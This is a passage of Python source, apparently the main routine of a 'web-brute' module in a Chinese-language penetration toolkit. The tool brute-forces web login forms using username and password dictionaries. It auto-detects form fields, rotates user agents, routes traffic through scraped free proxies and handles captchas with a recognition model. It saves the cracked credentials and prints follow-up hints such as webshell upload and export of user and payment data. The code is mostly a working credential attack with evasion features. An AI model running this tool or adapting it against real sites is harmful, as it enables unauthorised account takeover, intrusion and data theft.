        logger.info(f"[auto-detect] 探测 {scheme}://{args.host}:{port}{get_path}")
        try:
            detected_cfg = detect_login_config(
                host=args.host, port=port, scheme=scheme,
                path=args.path, get_path=get_path,
                ua=None,    # 探测用默认 UA,不影响后续扫描 sticky UA
                timeout=min(args.timeout, 5),
            )
        except Exception as e:
            # Round 6: 收敛 — 探测异常时单次 warning + 明确告知走默认 (避免反复刷屏)
            logger.warning(f"[auto-detect] 探测失败,fallback 到默认 (--user-field username 等): "
                          f"{type(e).__name__}: {e}")
            detected_cfg = None
        if detected_cfg is not None:
            logger.info(
                f"[auto-detect] method={detected_cfg.method} body_format={detected_cfg.body_format} "
                f"user_field={detected_cfg.user_field} pass_field={detected_cfg.pass_field} "
                f"vcode_url={detected_cfg.vcode_url} vcode_field={detected_cfg.vcode_field} "
                f"csrf_field={detected_cfg.csrf_field} password_transform={detected_cfg.password_transform}"
            )
            logger.info(f"[auto-detect] 置信度: {detected_cfg.confidence}")
            merged = _merge_detect_config(args, detected_cfg)
            logger.info(f"[auto-detect] 合并结果(用户显式传值优先): {merged}")
        else:
            merged = {
                "method": "POST", "user_field": "username", "pass_field": "password",
                "body_format": "form", "vcode_field": "verifycode",
                "csrf_field": None, "csrf_value": None,
                "password_transform": None,
            }
    else:
        # 不开 --auto-detect:SUPPRESS 缺失的字段用 default
        merged = {
            "method":              _resolve_arg(args, "method", "POST"),
            "user_field":          _resolve_arg(args, "user_field", "username"),
            "pass_field":          _resolve_arg(args, "pass_field", "password"),
            "body_format":         _resolve_arg(args, "body_format", "form"),
            "vcode_field":         _resolve_arg(args, "vcode_field", "verifycode"),
            "csrf_field":          None,
            "csrf_value":          None,
            "password_transform":  getattr(args, "password_transform", None),
        }

    # === vcode_url 优先级:用户显式传 > auto-detect 结果 > None ===
    # vcode_url default 是 None,语义上"用户传了"= args.vcode_url 非空;SUPPRESS 不适用
    vcode_url = args.vcode_url or (detected_cfg.vcode_url if detected_cfg else None)
    if vcode_url:
        logger.info(
            f"vcode 配置: retry={args.vcode_retry} model={args.vcode_model}"
            f" length={args.vcode_length or 'auto'}"
            f" field={merged['vcode_field']}"
        )

    users = load_passwords(args.users)
    if not users:
        logger.error("用户字典为空或不存在")
        sys.exit(2)
    passwords = load_passwords(args.passwords)
    if not passwords:
        logger.error("密码字典为空或不存在")
        sys.exit(2)

    # UA 池(整次扫描用一个 sticky UA)
    # 优先级: --ua-file > wordlists/useragents.dict > 内置 DEFAULT_UA_POOL
    if args.ua_file:
        ua_pool = load_ua_pool(args.ua_file)
    else:
        ua_pool = load_ua_pool(PATH_USERAGENTS)
        logger.info(f"使用 wordlist 默认 UA 字典: {PATH_USERAGENTS.name} ({len(ua_pool)} 条)")
    if not ua_pool:
        ua_pool = list(DEFAULT_UA_POOL)
    chosen_ua = random.choice(ua_pool)

    # 代理池
    proxy_pool: Optional[ProxyPool] = None
    if args.proxy_file:
        try:
            # S8:大小上限检查(防恶意大文件 OOM)
            file_size = Path(args.proxy_file).stat().st_size
            if file_size > args.max_proxy_file_size:
                logger.error(
                    f"proxy-file 过大: {file_size} bytes > 上限 {args.max_proxy_file_size}"
                )
                if args.proxy_required:
                    sys.exit(1)
            with open(args.proxy_file, "r", encoding="utf-8", errors="replace") as f:
                raw_proxies = [line.strip() for line in f if line.strip() and not line.startswith("#")]
            # 校验每条格式
            raw_proxies = [p for p in raw_proxies if validate_proxy(p)]
            if raw_proxies:
                proxy_pool = ProxyPool(raw_proxies)
                logger.info(f"代理池就绪(文件): {len(raw_proxies)} 条")
            elif args.proxy_required:
                # S2:用户明确要求代理,但文件加载后为空 → 硬报错
                logger.error(f"proxy-file {args.proxy_file} 加载后为空(或全部格式非法)")
                sys.exit(1)
        except OSError as e:
            logger.warning(f"代理池文件读取失败,退化为直连: {e}")
            if args.proxy_required:
                sys.exit(1)
    elif args.fetch_proxies > 0:
        fetched = fetch_proxies(args.fetch_proxies)
        if fetched:
            proxy_pool = ProxyPool(fetched)
            logger.info(f"代理池就绪(89ip): {len(fetched)} 条")
        else:
            # S2:默认静默退化;--proxy-required 时硬报错
            logger.warning("89ip 拉取为空,退化为直连")
            if args.proxy_required:
                logger.error("--proxy-required 已设但 89ip 拉取为空,无法继续")
                sys.exit(1)

    # SSL / redirect
    verify_ssl = not args.no_ssl_verify
    follow_redirects = not args.no_follow_redirect

    creds = scan_target(
        host=args.host, port=port, scheme=scheme,
        users=users, passwords=passwords,
        method=merged["method"], path=args.path,
        user_field=merged["user_field"], pass_field=merged["pass_field"],
        body_format=merged["body_format"], body_template=args.body_template,
        success_string=args.success_string, fail_string=args.fail_string,
        success_status=args.success_status,
        success_redirect=args.success_redirect,
        threads=args.threads, timeout=args.timeout,
        delay=args.delay, max_errors=args.max_errors,
        proxy_pool=proxy_pool,
        verify_ssl=verify_ssl, follow_redirects=follow_redirects,
        ua=chosen_ua,
        vcode_url=vcode_url, vcode_field=merged["vcode_field"],
        csrf_field=merged["csrf_field"], csrf_value=merged["csrf_value"],
        password_transform=merged["password_transform"],
        vcode_retry=args.vcode_retry, vcode_model=args.vcode_model,
        vcode_length=args.vcode_length,
    )

    if creds and args.output:
        # Round 2: 落盘失败 → sys.exit(1) (业务错), 与 scan-* / mysql/ssh/redis 完全对齐
        try:
            for u, p in creds:
                save_result(
                    args.output,
                    f"{scheme}://{args.host}:{port}{args.path} 用户名:{u} 密码:{mask_credential(p)}",
                )
            logger.info(f"结果已保存至 {args.output}")
        except OSError as e:
            logger.error(f"落盘失败: {e}")
            sys.exit(1)

    # === --report opt-in: 落盘后生成报告 (P0-3) ===
    if getattr(args, 'report', None):
        try:
            from tools.report_generator import generate_report
            import time as _time  # Path 走文件顶部 from pathlib import Path (P1-3 v2.2.0 修 UnboundLocalError)
            _end_time = _time.strftime('%Y-%m-%d %H:%M:%S')
            _target = getattr(args, 'url', None) or f"{scheme}://{args.host}:{port}" or str(args)
            _metadata = {
                'tool': 'web-brute',
                'target_range': str(_target),
                'operator': os.environ.get('USERNAME') or os.environ.get('USER') or 'unknown',
                'scan_start_time': getattr(args, '_start_time', _end_time),
                'scan_end_time': _end_time,
            }
            # v2.3.0 codereview B-004: --report 必须 --output 非空;否则给明确指引并跳过
            if not args.output:
                logger.warning(
                    "[--report] 需要先传 --output 才能生成报告 (例: --output result.txt --report html). "
                    "已跳过报告生成。"
                )
                return 0
            _output_path = Path(args.output).with_suffix(f'.{args.report}')
            generate_report(
                results_dir=Path(args.output).parent,
                output_path=_output_path,
                fmt=args.report,
                metadata=_metadata,
            )
            print(f"[+] 报告已生成: {_output_path}")
        except Exception as e:
            logger.warning(f"[--report] 报告生成失败 (不阻断主流程): {e}")

    # Round 5: --dry-run-exploit 命中后仅打印 hit + URL (web 无文件利用)
    if creds and getattr(args, "dry_run_exploit", False):
        u, p = creds[0]
        logger.info(f"[DRY-RUN] {scheme}://{args.host}:{port}{args.path} 命中弱口令 (已遮蔽), 跳过交互")
        cprint(f"\n[*] 预览: 浏览器打开登录页手动验证")
        cprint(f"    URL:      {scheme}://{args.host}:{port}{args.path}")
        cprint(f"    用户名:   {u}")
        cprint(f"    密码:     {mask_credential(p)}")
        cprint(f"    1) 浏览器登录后, 检查 cookie/session 复用, 可能 RCE 取决于应用")
        cprint(f"    2) 部分 CMS 后台可上传 webshell (PHP 等), 需手工操作")
        cprint(f"    3) 数据导出 (用户/订单/支付信息), 取决于应用功能")
        return


if __name__ == "__main__":
    main()
